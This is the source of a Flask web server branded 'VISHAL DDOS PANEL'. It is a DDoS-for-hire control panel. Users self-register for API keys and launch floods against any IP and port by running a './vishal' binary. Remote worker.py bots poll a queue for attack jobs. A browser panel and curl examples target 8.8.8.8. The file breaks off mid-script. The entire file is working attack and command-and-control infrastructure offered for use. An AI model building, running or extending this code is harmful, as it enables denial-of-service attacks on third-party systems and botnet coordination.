#!/usr/bin/env python3

from flask import Flask, request, jsonify
import subprocess
import threading
import time
import os
import socket
import json
import secrets
import psutil
from datetime import datetime, timedelta
from functools import wraps
from collections import defaultdict
import logging

app = Flask(__name__)

# ============ CONFIGURATION ============
CONFIG = {
    "host": "0.0.0.0",
    "port": 80,
    "vishal_binary": "./vishal",
    "max_duration": 300,
    "max_threads": 900,
    "api_keys_file": "api_keys.json",
    "workers_file": "workers.json"
}

# Store attacks
active_attacks = {}

# Store worker information
worker_stats = {
    "total_workers": 0,
    "active_workers": 0,
    "workers_by_attack": {},
    "system_workers": 0,
    "last_checked": datetime.now().isoformat(),
    "pending_attacks": 0
}

# Track registered workers
registered_workers = {}

# Pending attacks queue (for workers to pick up)
pending_attacks = []

# Attack queue (for immediate processing)
attack_queue = []

# ============ LOGGING SETUP ============
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# ============ GET LOCALHOST IP ============
def get_localhost_ip():
    """Get the localhost IP address automatically"""
    try:
        # Create a socket connection to get the local IP
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        # This doesn't actually connect, just prepares the socket
        s.connect(('8.8.8.8', 80))
        local_ip = s.getsockname()[0]
        s.close()
        return local_ip
    except Exception:
        # Fallback to localhost
        return "127.0.0.1"

# Get server IP once at startup
SERVER_IP = get_localhost_ip()
logger.info(f"Server IP detected: {SERVER_IP}")

# ============ WORKER MONITORING ============
def count_vishal_workers():
    """Count all vishal processes running on system"""
    try:
        count = 0
        for proc in psutil.process_iter(['pid', 'name', 'cmdline']):
            try:
                cmdline = proc.info['cmdline']
                if cmdline and any('vishal' in str(arg).lower() for arg in cmdline):
                    count += 1
            except (psutil.NoSuchProcess, psutil.AccessDenied, KeyError):
                continue
        return count
    except Exception as e:
        logger.error(f"Error counting workers: {e}")
        return 0

def update_worker_stats():
    """Update worker statistics continuously"""
    while True:
        try:
            # Count system-wide vishal processes
            system_count = count_vishal_workers()
            
            # Calculate active workers from active_attacks
            active_count = 0
            workers_by_attack = {}
            running_attacks = 0
            
            for attack_id, attack in active_attacks.items():
                status = attack.get("status", "")
                if status == "running":
                    # Check if process is actually running
                    process = attack.get("process")
                    if process and process.poll() is None:
                        threads = attack.get("threads", 0)
                        active_count += int(threads)
                        workers_by_attack[attack_id] = int(threads)
                        running_attacks += 1
                elif status == "pending":
                    # Count pending attacks
                    pass
            
            # Update stats
            worker_stats["total_workers"] = system_count
            worker_stats["active_workers"] = active_count
            worker_stats["workers_by_attack"] = workers_by_attack
            worker_stats["system_workers"] = system_count
            worker_stats["last_checked"] = datetime.now().isoformat()
            worker_stats["pending_attacks"] = len([a for a in active_attacks.values() 
                                                  if a.get("status") == "pending"])
            
            # Cleanup old workers
            cleanup_old_workers()
            
        except Exception as e:
            logger.error(f"Error updating worker stats: {e}")
        
        time.sleep(3)  # Update every 3 seconds

def cleanup_old_workers():
    """Remove workers that haven't checked in for a while"""
    current_time = time.time()
    workers_to_remove = []
    
    for worker_id, worker_info in registered_workers.items():
        last_seen = worker_info.get("last_seen", 0)
        if current_time - last_seen > 30:  # 30 seconds timeout
            workers_to_remove.append(worker_id)
    
    for worker_id in workers_to_remove:
        del registered_workers[worker_id]
        logger.info(f"Removed inactive worker: {worker_id}")

# ============ SIMPLE API KEY SYSTEM ============
def load_api_keys():
    """Load API keys from JSON file"""
    if os.path.exists(CONFIG['api_keys_file']):
        try:
            with open(CONFIG['api_keys_file'], 'r') as f:
                return json.load(f)
        except:
            return {}
    return {}

def save_api_keys(api_keys):
    """Save API keys to JSON file"""
    with open(CONFIG['api_keys_file'], 'w') as f:
        json.dump(api_keys, f, indent=2)

def generate_api_key(username):
    """Generate API key for new user"""
    api_key = f"vishal_{secrets.token_hex(16)}"
    api_keys = load_api_keys()
    
    api_keys[api_key] = {
        "username": username,
        "created": datetime.now().isoformat(),
        "requests": 0,
        "last_used": datetime.now().isoformat(),
        "total_attacks": 0,
        "active_attacks": 0
    }
    
    save_api_keys(api_keys)
    return api_key

# ============ AUTHENTICATION DECORATOR ============
def require_api_key(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        api_key = request.headers.get('X-API-Key') or request.args.get('api_key')
        
        if not api_key:
            return jsonify({
                "status": "error",
                "message": "API key required",
                "hint": "Add ?api_key=YOUR_KEY or header: X-API-Key: YOUR_KEY"
            }), 401
        
        api_keys = load_api_keys()
        if api_key not in api_keys:
            return jsonify({
                "status": "error",
                "message": "Invalid API key"
            }), 401
        
        # Update last used
        api_keys[api_key]["last_used"] = datetime.now().isoformat()
        api_keys[api_key]["requests"] = api_keys[api_key].get("requests", 0) + 1
        save_api_keys(api_keys)
        
        return f(*args, **kwargs)
    return decorated_function

# ============ ATTACK EXECUTION ============
def execute_vishal(attack_id, ip, port, duration, threads, username=""):
    """Execute ./vishal binary - IMMEDIATE EXECUTION"""
    try:
        # Check if binary exists
        if not os.path.exists(CONFIG['vishal_binary']):
            logger.error(f"vishal binary not found: {CONFIG['vishal_binary']}")
            return False
        
        # Make executable
        os.chmod(CONFIG['vishal_binary'], 0o755)
        
        # Build command
        cmd = [
            CONFIG['vishal_binary'],
            ip,
            str(port),
            str(duration),
            str(threads)
        ]
        
        logger.info(f"\n⚡ [User: {username}]")
        logger.info(f"   Command: {' '.join(cmd)}")
        logger.info(f"   Attack ID: {attack_id}")
        logger.info(f"   Workers: {threads}")
        
        # Execute immediately
        process = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True
        )
        
        # Store attack info with "running" status immediately
        active_attacks[attack_id] = {
            "process": process,
            "pid": process.pid,
            "target": f"{ip}:{port}",
            "duration": int(duration),
            "threads": int(threads),
            "username": username,
            "start_time": datetime.now().isoformat(),
            "status": "running",  # IMMEDIATELY SET TO RUNNING
            "workers_allocated": int(threads),
            "command": ' '.join(cmd)
        }
        
        logger.info(f"✅ Attack {attack_id} started immediately (PID: {process.pid})")
        
        # Monitor in background
        def monitor():
            try:
                stdout, stderr = process.communicate(timeout=int(duration) + 10)
                
                # Update status
                if attack_id in active_attacks:
                    active_attacks[attack_id]["status"] = "completed"
                    active_attacks[attack_id]["end_time"] = datetime.now().isoformat()
                    active_attacks[attack_id]["output"] = stdout
                    if stderr:
                        active_attacks[attack_id]["error"] = stderr
                    
                    logger.info(f"✅ Attack {attack_id} completed")
                    
                    # Remove after 1 hour
                    def cleanup():
                        time.sleep(3600)
                        if attack_id in active_attacks:
                            del active_attacks[attack_id]
                    
                    threading.Thread(target=cleanup, daemon=True).start()
            except subprocess.TimeoutExpired:
                logger.warning(f"⚠️ Attack {attack_id} timed out, killing...")
                process.kill()
                if attack_id in active_attacks:
                    active_attacks[attack_id]["status"] = "timeout"
            except Exception as e:
                logger.error(f"❌ Error monitoring attack {attack_id}: {e}")
        
        threading.Thread(target=monitor, daemon=True).start()
        
        return True
        
    except Exception as e:
        logger.error(f"❌ Error executing vishal: {e}")
        return False

def queue_attack_for_workers(attack_id, ip, port, duration, threads, username=""):
    """Queue attack for worker.py to pick up"""
    attack_info = {
        "attack_id": attack_id,
        "target": f"{ip}:{port}",
        "duration": int(duration),
        "threads": int(threads),
        "username": username,
        "created": datetime.now().isoformat(),
        "status": "pending"  # Will be picked up by workers
    }
    
    active_attacks[attack_id] = attack_info
    pending_attacks.append(attack_info)
    
    logger.info(f"📋 Attack {attack_id} queued for workers")
    return True

# ============ API ENDPOINTS ============
@app.route('/')
def home():
    """Home page - Public access without API key"""
    # Count stats
    running_attacks = len([a for a in active_attacks.values() if a.get("status") == "running"])
    pending_count = len([a for a in active_attacks.values() if a.get("status") == "pending"])
    
    return jsonify({
        "api": "RAJA Public API",
        "server": f"http://{SERVER_IP}:{CONFIG['port']}",
        "status": "online",
        "stats": {
            "total_attacks": len(active_attacks),
            "running_attacks": running_attacks,
            "pending_attacks": pending_count,
            "workers": {
                "active": worker_stats["active_workers"],
                "system_total": worker_stats["system_workers"]
            }
        },
        "endpoints": {
            "register": f"http://{SERVER_IP}:{CONFIG['port']}/register?username=YOUR_NAME",
            "attack": f"http://{SERVER_IP}:{CONFIG['port']}/attack?ip=TARGET&port=PORT&time=TIME&threads=THREADS&api_key=YOUR_KEY",
            "status": f"http://{SERVER_IP}:{CONFIG['port']}/status",
            "workers": f"http://{SERVER_IP}:{CONFIG['port']}/workers",
            "worker_attacks": f"http://{SERVER_IP}:{CONFIG['port']}/worker/attacks",
            "web_interface": f"http://{SERVER_IP}:{CONFIG['port']}/web"
        },
        "limits": {
            "max_duration": f"{CONFIG['max_duration']} seconds",
            "max_threads": CONFIG['max_threads']
        },
        "worker_mode": "ACTIVE (Instant execution)"
    })

@app.route('/worker/attacks', methods=['GET'])
@require_api_key
def get_worker_attacks():
    """Endpoint for worker.py to get pending attacks"""
    api_key = request.headers.get('X-API-Key') or request.args.get('api_key')
    
    # Get worker info
    worker_ip = request.remote_addr
    worker_id = request.args.get('worker_id', f"worker_{worker_ip}_{int(time.time())}")
    
    # Update worker registration
    registered_workers[worker_id] = {
        "ip": worker_ip,
        "last_seen": time.time(),
        "user_agent": request.headers.get('User-Agent', 'Unknown')
    }
    
    # Get all attacks that should be processed by workers
    attacks_to_process = []
    
    for attack_id, attack in active_attacks.items():
        status = attack.get("status", "")
        if status == "pending":
            # Add attack to response
            attacks_to_process.append({
                "attack_id": attack_id,
                "target": attack.get("target", ""),
                "duration": attack.get("duration", 60),
                "threads": attack.get("threads", 10),
                "username": attack.get("username", ""),
                "created": attack.get("created", "")
            })
        elif status == "running" and attack.get("process") is None:
            # Attack marked as running but no process - needs worker
            attacks_to_process.append({
                "attack_id": attack_id,
                "target": attack.get("target", ""),
                "duration": attack.get("duration", 60),
                "threads": attack.get("threads", 10),
                "username": attack.get("username", ""),
                "created": attack.get("created", ""),
                "needs_worker": True
            })
    
    return jsonify({
        "status": "success",
        "worker_id": worker_id,
        "attacks": attacks_to_process,
        "count": len(attacks_to_process),
        "server_time": datetime.now().isoformat(),
        "message": f"Found {len(attacks_to_process)} attacks to process"
    })

@app.route('/workers', methods=['GET'])
def workers_info():
    """Show worker statistics"""
    # Update stats before showing
    system_count = count_vishal_workers()
    worker_stats["system_workers"] = system_count
    worker_stats["last_checked"] = datetime.now().isoformat()
    
    # Calculate active workers
    active_count = 0
    workers_by_attack = {}
    
    for attack_id, attack in active_attacks.items():
        status = attack.get("status", "")
        if status == "running":
            threads = attack.get("threads", 0)
            active_count += int(threads)
            workers_by_attack[attack_id] = {
                "workers": int(threads),
                "target": attack.get("target"),
                "username": attack.get("username", "unknown"),
                "started": attack.get("start_time"),
                "duration": attack.get("duration", 0),
                "pid": attack.get("pid", "N/A")
            }
    
    worker_stats["active_workers"] = active_count
    worker_stats["workers_by_attack"] = workers_by_attack
    
    # Count registered workers
    active_registered = sum(1 for w in registered_workers.values() 
                           if time.time() - w.get("last_seen", 0) < 30)
    
    return jsonify({
        "status": "success",
        "workers": {
            "active_workers": active_count,
            "system_workers": system_count,
            "registered_workers": active_registered,
            "workers_by_attack": workers_by_attack,
            "total_active_attacks": len([a for a in active_attacks.values() if a.get("status") == "running"]),
            "pending_attacks": len([a for a in active_attacks.values() if a.get("status") == "pending"]),
            "last_updated": worker_stats["last_checked"]
        },
        "registered_workers_list": [
            {
                "id": wid,
                "ip": info["ip"],
                "last_seen": datetime.fromtimestamp(info["last_seen"]).strftime('%H:%M:%S'),
                "age": int(time.time() - info["last_seen"])
            }
            for wid, info in registered_workers.items()
            if time.time() - info.get("last_seen", 0) < 30
        ]
    })

@app.route('/register', methods=['GET'])
def register():
    """Register for API key"""
    username = request.args.get('username', '').strip()
    
    if not username:
        return jsonify({
            "status": "error",
            "message": "Username required",
            "example": "/register?username=yourname"
        }), 400
    
    api_key = generate_api_key(username)
    
    return jsonify({
        "status": "success",
        "message": "API key generated",
        "username": username,
        "api_key": api_key,
        "server": f"http://{SERVER_IP}:{CONFIG['port']}",
        "usage_example": f"curl 'http://{SERVER_IP}:{CONFIG['port']}/attack?ip=8.8.8.8&port=80&time=30&threads=10&api_key={api_key}'",
        "worker_example": f"python3 worker.py (with API key in api_key.txt)",
        "warning": "Keep your API key secure! Do not share."
    })

@app.route('/attack', methods=['GET'])
@require_api_key
def attack():
    """Main attack endpoint - INSTANT EXECUTION"""
    try:
        # Get parameters
        ip = request.args.get('ip', '').strip()
        port = request.args.get('port', '80')
        duration = request.args.get('time', '60')
        threads = request.args.get('threads', '10')
        api_key = request.args.get('api_key', '')
        
        # Validation
        if not ip:
            return jsonify({
                "status": "error",
                "message": "Target IP required",
                "example": "/attack?ip=8.8.8.8&port=80&time=60&threads=10&api_key=YOUR_KEY"
            }), 400
        
        # Check limits
        try:
            duration_int = int(duration)
            threads_int = int(threads)
            
            if duration_int <= 0:
                return jsonify({
                    "status": "error",
                    "message": "Duration must be positive"
                }), 400
            
            if duration_int > CONFIG['max_duration']:
                return jsonify({
                    "status": "error",
                    "message": f"Duration exceeds maximum {CONFIG['max_duration']} seconds"
                }), 400
            
            if threads_int <= 0:
                return jsonify({
                    "status": "error",
                    "message": "Threads must be positive"
                }), 400
            
            if threads_int > CONFIG['max_threads']:
                return jsonify({
                    "status": "error",
                    "message": f"Threads exceed maximum {CONFIG['max_threads']}"
                }), 400
                
        except ValueError:
            return jsonify({
                "status": "error",
                "message": "Invalid duration or threads value"
            }), 400
        
        # Get username from API key
        api_keys = load_api_keys()
        username = api_keys.get(api_key, {}).get("username", "unknown")
        
        # Update user stats
        if api_key in api_keys:
            api_keys[api_key]["total_attacks"] = api_keys[api_key].get("total_attacks", 0) + 1
            save_api_keys(api_keys)
        
        # Generate attack ID
        attack_id = f"vishal_{int(time.time())}_{secrets.token_hex(6)}"
        
        # Check binary
        if not os.path.exists(CONFIG['vishal_binary']):
            return jsonify({
                "status": "error",
                "message": "Service temporarily unavailable",
                "fix": "Contact administrator"
            }), 503
        
        # EXECUTE ATTACK IMMEDIATELY
        success = execute_vishal(attack_id, ip, port, duration, threads, username)
        
        if success:
            return jsonify({
                "status": "success",
                "message": "⚡ ATTACK LAUNCHED SUCCESSFULLY!",
                "attack_id": attack_id,
                "target": f"{ip}:{port}",
                "duration": f"{duration} seconds",
                "threads": threads,
                "workers_allocated": threads,
                "username": username,
                "execution_mode": "IMMEDIATE",
                "pid": active_attacks[attack_id].get("pid", "N/A"),
                "status_url": f"http://{SERVER_IP}:{CONFIG['port']}/status?attack_id={attack_id}",
                "workers_url": f"http://{SERVER_IP}:{CONFIG['port']}/workers",
                "start_time": datetime.now().isoformat(),
                "server": f"http://{SERVER_IP}:{CONFIG['port']}"
            })
        else:
            # Fallback: Queue for workers
            queue_success = queue_attack_for_workers(attack_id, ip, port, duration, threads, username)
            
            if queue_success:
                return jsonify({
                    "status": "queued",
                    "message": "Attack queued for worker processing",
                    "attack_id": attack_id,
                    "target": f"{ip}:{port}",
                    "duration": f"{duration} seconds",
                    "threads": threads,
                    "username": username,
                    "execution_mode": "QUEUED",
                    "status_url": f"http://{SERVER_IP}:{CONFIG['port']}/status?attack_id={attack_id}",
                    "note": "Worker will pick up this attack shortly"
                })
            else:
                return jsonify({
                    "status": "error",
                    "message": "Failed to start attack"
                }), 500
            
    except Exception as e:
        logger.error(f"Error in attack endpoint: {e}")
        return jsonify({
            "status": "error",
            "message": str(e)
        }), 400

@app.route('/status', methods=['GET'])
def status():
    """Check attack status (public access)"""
    attack_id = request.args.get('attack_id', '')
    api_key = request.args.get('api_key', '')
    detailed = request.args.get('detailed', 'false').lower() == 'true'
    
    if attack_id:
        # Specific attack status
        if attack_id in active_attacks:
            attack = active_attacks[attack_id]
            
            # Check if user owns this attack
            api_keys = load_api_keys()
            username = api_keys.get(api_key, {}).get("username", "")
            
            response = {
                "attack_id": attack_id,
                "target": attack["target"],
                "duration": attack["duration"],
                "threads": attack["threads"],
                "workers": attack.get("workers_allocated", attack["threads"]),
                "status": attack["status"],
                "started": attack["start_time"],
                "username": attack.get("username", "unknown"),
                "pid": attack.get("pid", "N/A") if detailed else "hidden"
            }
            
            # Add end time if completed
            if attack["status"] == "completed":
                response["ended"] = attack.get("end_time", "")
                response["duration_actual"] = attack.get("actual_duration", "")
            
            # Add command if detailed
            if detailed and "command" in attack:
                response["command"] = attack["command"]
            
            return jsonify(response)
        else:
            return jsonify({
                "status": "error",
                "message": "Attack not found or completed"
            }), 404
    else:
        # List all attacks (including pending)
        attacks_list = []
        for aid, attack in active_attacks.items():
            attack_info = {
                "attack_id": aid,
                "target": attack["target"],
                "status": attack["status"],
                "workers": attack.get("workers_allocated", attack.get("threads", 0)),
                "started": attack.get("start_time"),
                "duration": attack.get("duration", 0),
                "username": attack.get("username", "unknown")[:10] + "..."
            }
            
            # Add PID for running attacks
            if attack["status"] == "running" and "pid" in attack:
                attack_info["pid"] = attack["pid"]
            
            attacks_list.append(attack_info)
        
        # Sort by start time (newest first)
        attacks_list.sort(key=lambda x: x.get("started", ""), reverse=True)
        
        # Get stats
        running_count = len([a for a in active_attacks.values() if a.get("status") == "running"])
        pending_count = len([a for a in active_attacks.values() if a.get("status") == "pending"])
        completed_count = len([a for a in active_attacks.values() if a.get("status") == "completed"])
        
        # Get worker stats
        active_workers = sum(a.get("workers_allocated", 0) for a in active_attacks.values() 
                           if a.get("status") == "running")
        system_workers = count_vishal_workers()
        
        return jsonify({
            "total_attacks": len(active_attacks),
            "running_attacks": running_count,
            "pending_attacks": pending_count,
            "completed_attacks": completed_count,
            "total_workers": active_workers,
            "system_processes": system_workers,
            "attacks": attacks_list[:20]  # Limit to 20
        })

@app.route('/web', methods=['GET'])
def web_interface():
    """Web interface for browsers - UPDATED with instant attack info"""
    html = f"""
    <!DOCTYPE html>
    <html>
    <head>
        <title>⚡ VISHAL DDOS SERVER - Instant Attacks</title>
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <style>
            body {{
                font-family: 'Courier New', monospace;
                max-width: 1200px;
                margin: 0 auto;
                padding: 20px;
                background: #0a0a0a;
                color: #00ff00;
                line-height: 1.6;
            }}
            .container {{
                background: rgba(20, 20, 30, 0.9);
                padding: 25px;
                border-radius: 15px;
                border: 2px solid #00ff00;
                box-shadow: 0 0 20px rgba(0, 255, 0, 0.3);
            }}
            h1, h2, h3 {{ 
                color: #ff6600; 
                text-shadow: 0 0 10px rgba(255, 102, 0, 0.5);
                border-bottom: 1px solid #444;
                padding-bottom: 10px;
            }}
            .stats-grid {{
                display: grid;
                grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
                gap: 15px;
                margin: 20px 0;
            }}
            .stat-card {{
                background: linear-gradient(135deg, #001a33, #003366);
                padding: 20px;
                border-radius: 10px;
                border: 1px solid #0077cc;
                text-align: center;
                transition: transform 0.3s;
            }}
            .stat-card:hover {{
                transform: translateY(-5px);
                box-shadow: 0 5px 15px rgba(0, 119, 204, 0.4);
            }}
            .stat-value {{
                font-size: 32px;
                font-weight: bold;
                color: #00ccff;
                margin: 10px 0;
            }}
            .stat-label {{
                font-size: 14px;
                color: #88aaff;
                text-transform: uppercase;
                letter-spacing: 1px;
            }}
            .form-section {{
                background: rgba(0, 30, 60, 0.7);
                padding: 20px;
                border-radius: 10px;
                margin: 25px 0;
                border: 1px solid #00aaff;
            }}
            input, select, button {{
                width: 100%;
                padding: 12px 15px;
                margin: 10px 0;
                border: 2px solid #00ff00;
                background: rgba(0, 0, 0, 0.7);
                color: #ffffff;
                border-radius: 5px;
                font-family: 'Courier New', monospace;
                font-size: 16px;
                box-sizing: border-box;
            }}
            button {{
                background: linear-gradient(45deg, #ff3300, #ff6600);
                color: white;
                font-weight: bold;
                cursor: pointer;
                border: none;
                text-transform: uppercase;
                letter-spacing: 1px;
                transition: all 0.3s;
            }}
            button:hover {{
                background: linear-gradient(45deg, #ff6600, #ff3300);
                box-shadow: 0 0 15px rgba(255, 102, 0, 0.7);
            }}
            .result-box {{
                background: rgba(0, 40, 0, 0.3);
                padding: 20px;
                border-radius: 10px;
                margin-top: 20px;
                border-left: 5px solid #00ff00;
                word-break: break-all;
            }}
            .table-container {{
                overflow-x: auto;
                margin: 20px 0;
            }}
            .attack-table {{
                width: 100%;
                border-collapse: collapse;
                font-size: 14px;
            }}
            .attack-table th {{
                background: rgba(255, 69, 0, 0.3);
                padding: 12px;
                text-align: left;
                border: 1px solid #444;
            }}
            .attack-table td {{
                padding: 10px;
                border: 1px solid #333;
            }}
            .attack-table tr:nth-child(even) {{
                background: rgba(255, 255, 255, 0.05);
            }}
            .attack-table tr:hover {{
                background: rgba(0, 255, 0, 0.1);
            }}
            .status-running {{ color: #00ff00; font-weight: bold; }}
            .status-pending {{ color: #ffff00; }}
            .status-completed {{ color: #888888; }}
            .log-output {{
                background: #000;
                color: #0f0;
                padding: 15px;
                border-radius: 5px;
                font-family: monospace;
                max-height: 300px;
                overflow-y: auto;
                margin: 10px 0;
                border: 1px solid #0f0;
            }}
            .tab-container {{
                display: flex;
                margin-bottom: 20px;
                border-bottom: 1px solid #444;
            }}
            .tab {{
                padding: 10px 20px;
                cursor: pointer;
                background: #222;
                margin-right: 5px;
                border-radius: 5px 5px 0 0;
            }}
            .tab.active {{
                background: #ff6600;
                color: white;
            }}
            .tab-content {{
                display: none;
            }}
            .tab-content.active {{
                display: block;
            }}
            .worker-info {{
                background: rgba(0, 60, 120, 0.3);
                padding: 15px;
                border-radius: 10px;
                margin: 10px 0;
                border: 1px solid #0088ff;
            }}
            .api-key-display {{
                background: rgba(0, 0, 0, 0.5);
                padding: 10px;
                border-radius: 5px;
                font-family: monospace;
                color: #ffcc00;
                margin: 10px 0;
                word-break: break-all;
            }}
        </style>
    </head>
    <body>
        <div class="container">
            <h1>⚡ VISHAL DDOS PANEL - INSTANT ATTACKS</h1>
            <p style="color: #00ccff;">Server: http://{SERVER_IP}:{CONFIG['port']} | Mode: <span id="modeIndicator" style="color:#00ff00;">INSTANT EXECUTION</span></p>
            
            <div class="tab-container">
                <div class="tab active" onclick="switchTab('dashboard')">📊 Dashboard</div>
                <div class="tab" onclick="switchTab('attack')">🎯 Launch Attack</div>
                <div class="tab" onclick="switchTab('status')">📋 Attack Status</div>
                <div class="tab" onclick="switchTab('workers')">👥 Workers</div>
                <div class="tab" onclick="switchTab('api')">🔑 API</div>
            </div>
            
            <!-- DASHBOARD TAB -->
            <div id="dashboard" class="tab-content active">
                <h2>📊 REAL-TIME DASHBOARD</h2>
                
                <div class="stats-grid" id="dashboardStats">
                    <!-- Stats will be loaded by JavaScript -->
                </div>
                
                <div class="form-section">
                    <h3>🚀 Quick Attack</h3>
                    <div id="quickAttackForm">
                        <input type="text" id="quickApiKey" placeholder="API Key (get from API tab)">
                        <input type="text" id="quickTarget" placeholder="Target IP:Port (e.g., 8.8.8.8:80)">
                        <input type="number" id="quickTime" placeholder="Duration (seconds)" value="30">
                        <input type="number" id="quickThreads" placeholder="Threads" value="10">
                        <button onclick="quickAttack()">⚡ LAUNCH INSTANT ATTACK</button>
                    </div>
                    <div id="quickResult" class="result-box"></div>
                </div>
                
                <div class="form-section">
                    <h3>📈 Live Activity</h3>
                    <div class="log-output" id="activityLog">
                        <!-- Activity log will be shown here -->
                    </div>
                    <button onclick="clearLog()">Clear Log</button>
                </div>
            </div>
            
            <!-- ATTACK TAB -->
            <div id="attack" class="tab-content">
                <h2>🎯 LAUNCH ATTACK</h2>
                
                <div class="worker-info">
                    <h3>⚙️ Attack Configuration</h3>
                    <p><strong>Mode:</strong> Instant Execution (attacks start immediately)</p>
                    <p><strong>Max Duration:</strong> {CONFIG['max_duration']} seconds</p>
                    <p><strong>Max Threads:</strong> {CONFIG['max_threads']}</p>
                </div>
                
                <div class="form-section">
                    <h3>🔑 Step 1: Get API Key</h3>
                    <input type="text" id="username" placeholder="Choose a username">
                    <button onclick="registerUser()">Get API Key</button>
                    <div id="registerResult" class="result-box"></div>
                </div>
                
                <div class="form-section">
                    <h3>🎯 Step 2: Launch Attack</h3>
                    <input type="text" id="apiKey" placeholder="Paste your API key here">
                    <input type="text" id="targetIp" placeholder="Target IP (e.g., 8.8.8.8)" value="8.8.8.8">
                    <input type="number" id="targetPort" placeholder="Port" value="80">
                    <input type="number" id="duration" placeholder="Duration (seconds)" value="60" min="1" max="{CONFIG['max_duration']}">
                    <input type="number" id="threads" placeholder="Threads" value="10" min="1" max="{CONFIG['max_threads']}">
                    <button onclick="launchAttack()">🚀 LAUNCH ATTACK NOW</button>
                    <div id="attackResult" class="result-box"></div>
                </div>
            </div>
            
            <!-- STATUS TAB -->
            <div id="status" class="tab-content">
                <h2>📋 ATTACK STATUS</h2>
                
                <div class="form-section">
                    <h3>🔄 Live Updates</h3>
                    <button onclick="loadAttackStatus()">🔄 Refresh Status</button>
                    <button onclick="loadAllAttacks()">📋 Show All Attacks</button>
                    <div id="statusControls" style="margin-top: 15px;">
                        <input type="text" id="searchAttackId" placeholder="Search by Attack ID">
                        <button onclick="searchAttack()">🔍 Search</button>
                    </div>
                </div>
                
                <div class="table-container">
                    <div id="statusResult"></div>
                </div>
            </div>
            
            <!-- WORKERS TAB -->
            <div id="workers" class="tab-content">
                <h2>👥 WORKER MONITOR</h2>
                
                <div class="form-section">
                    <h3>📊 Worker Statistics</h3>
                    <div id="workerStatsDisplay">
                        <!-- Worker stats will be loaded here -->
                    </div>
                    <button onclick="loadWorkerStats()">🔄 Refresh Worker Stats</button>
                </div>
                
                <div class="table-container">
                    <div id="workerDetails"></div>
                </div>
            </div>
            
            <!-- API TAB -->
            <div id="api" class="tab-content">
                <h2>🔑 API ACCESS</h2>
                
                <div class="form-section">
                    <h3>📖 API Documentation</h3>
                    <div class="api-key-display">
                        <strong>Base URL:</strong> http://{SERVER_IP}:{CONFIG['port']}
                    </div>
                    
                    <h4>Endpoints:</h4>
                    <div class="api-key-display">
                        <strong>GET /register?username=NAME</strong><br>
                        Get API key for new user
                    </div>
                    
                    <div class="api-key-display">
                        <strong>GET /attack?ip=IP&port=PORT&time=TIME&threads=THREADS&api_key=KEY</strong><br>
                        Launch instant attack
                    </div>
                    
                    <div class="api-key-display">
                        <strong>GET /status</strong><br>
                        Check attack status
                    </div>
                    
                    <div class="api-key-display">
                        <strong>GET /workers</strong><br>
                        View worker statistics
                    </div>
                </div>
                
                <div class="form-section">
                    <h3>💻 cURL Examples</h3>
                    <div class="api-key-display">
                        <strong>Get API Key:</strong><br>
                        curl "http://{SERVER_IP}:{CONFIG['port']}/register?username=mybot"
                    </div>
                    
                    <div class="api-key-display">
                        <strong>Launch Attack:</strong><br>
                        curl "http://{SERVER_IP}:{CONFIG['port']}/attack?ip=8.8.8.8&port=80&time=60&threads=10&api_key=YOUR_KEY"
                    </div>
                    
                    <div class="api-key-display">
                        <strong>Check Status:</strong><br>
                        curl "http://{SERVER_IP}:{CONFIG['port']}/status"
                    </div>
                </div>
                
                <div class="form-section">
                    <h3>🤖 Worker Setup</h3>
                    <p>Run worker.py on another machine:</p>
                    <div class="api-key-display">
                        1. Add API key to api_key.txt<br>
                        2. Run: python3 worker.py<br>
                        3. Worker will automatically pick up attacks
                    </div>
                </div>
            </div>
        </div>
        
        <script>
            let currentTab = 'dashboard';
            let activityLog = [];
            
            function switchTab(tabName) {{
                // Hide all tabs
                document.querySelectorAll('.tab-content').forEach(tab => {{
                    tab.classList.remove('active');
                }});
                document.querySelectorAll('.tab').forEach(tab => {{
                    tab.classList.remove('active');
                }});
                
                // Show selected tab
                document.getElementById(tabName).classList.add('active');
                document.querySelector(`.tab[onclick="switchTab('${{tabName}}')"]`).classList.add('active');
                currentTab = tabName;
                
                // Load content for tab
                if (tabName === 'dashboard') {{
                    loadDashboardStats();
                    startActivityUpdates();
                }} else if (tabName === 'status') {{
                    loadAttackStatus();
                }} else if (tabName === 'workers') {{
                    loadWorkerStats();
                }}
            }}
            
            function addToLog(message, type = 'info') {{
                const timestamp = new Date().toLocaleTimeString();
                const logEntry = `[${{timestamp}}] ${{message}}`;
                activityLog.push(`<span class="log-${{type}}">${{logEntry}}</span>`);
                
                // Keep only last 20 entries
                if (activityLog.length > 20) {{
                    activityLog.shift();
                }}
                
                // Update display
                document.getElementById('activityLog').innerHTML = activityLog.join('<br>');
                document.getElementById('activityLog').scrollTop = document.getElementById('activityLog').scrollHeight;
            }}
            
            function clearLog() {{
                activityLog = [];
                document.getElementById('activityLog').innerHTML = '';
            }}
            
            function loadDashboardStats() {{
                fetch('/status')
                    .then(r => r.json())
                    .then(data => {{
                        const statsHtml = `
                            <div class="stat-card">
                                <div class="stat-value">${{data.total_attacks || 0}}</div>
                                <div class="stat-label">TOTAL ATTACKS</div>
                            </div>
                            <div class="stat-card">
                                <div class="stat-value">${{data.running_attacks || 0}}</div>
                                <div class="stat-label">RUNNING ATTACKS</div>
                            </div>
                            <div class="stat-card">
                                <div class="stat-value">${{data.pending_attacks || 0}}</div>
                                <div class="stat-label">PENDING ATTACKS</div>
                            </div>
                            <div class="stat-card">
                                <div class="stat-value">${{data.total_workers || 0}}</div>
                                <div class="stat-label">ACTIVE WORKERS</div>
                            </div>
                            <div class="stat-card">
                                <div class="stat-value">${{data.system_processes || 0}}</div>
                                <div class="stat-label">SYSTEM PROCESSES</div>
                            </div>
                            <div class="stat-card">
                                <div class="stat-value">${{data.completed_attacks || 0}}</div>
                                <div class="stat-label">COMPLETED</div>
                            </div>
                        `;
                        document.getElementById('dashboardStats').innerHTML = statsHtml;
                    }});
                
                // Also load workers stats
                loadWorkerStatsBrief();
            }}
            
            function loadWorkerStatsBrief() {{
                fetch('/workers')
                    .then(r => r.json())
                    .then(data => {{
                        if (data.status === 'success') {{
                            const workerCount = data.workers.registered_workers || 0;
                            document.getElementById('modeIndicator').textContent = 
